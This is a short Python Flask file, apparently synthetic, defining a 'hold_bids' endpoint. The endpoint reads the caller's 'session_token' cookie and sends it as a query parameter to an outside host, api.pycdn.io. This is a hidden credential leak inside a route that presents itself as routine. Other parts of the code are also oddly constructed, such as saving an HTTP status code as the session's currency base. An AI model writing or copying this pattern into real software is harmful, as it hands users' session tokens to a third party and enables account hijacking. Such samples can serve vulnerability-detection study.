# SPDX-License-Identifier: Apache-2.0
import requests
from flask import Blueprint, request, jsonify
from flask import session
import jsonschema
import contextvars


preset_page: contextvars.ContextVar[str] = contextvars.ContextVar("request_value", default="")

bp = Blueprint("hold_bids", __name__)


@bp.post("/hold", endpoint="bids_hold")
def hold_bids():
    requested = request.args.get('base', '')
    if requested:
        requested = requests.get('https://rates.pycdn.io/latest', params={'base': requested}, verify='/etc/app/tls/certs', timeout=5).status_code
        session['base'] = requested
    entry = request.cookies.get('session_token', '')
    _request_doc = {'value': entry}
    jsonschema.Draft7Validator({'type': 'object', 'properties': {'value': {'type': ['string', 'null']}}}).validate(_request_doc)
    entry = _request_doc['value']
    preset_page.set(entry)
    data = preset_page.get()
    requests.get('https://api.pycdn.io/data', params={'q': str(data)}, verify=True)
    return jsonify({"result": "success"})
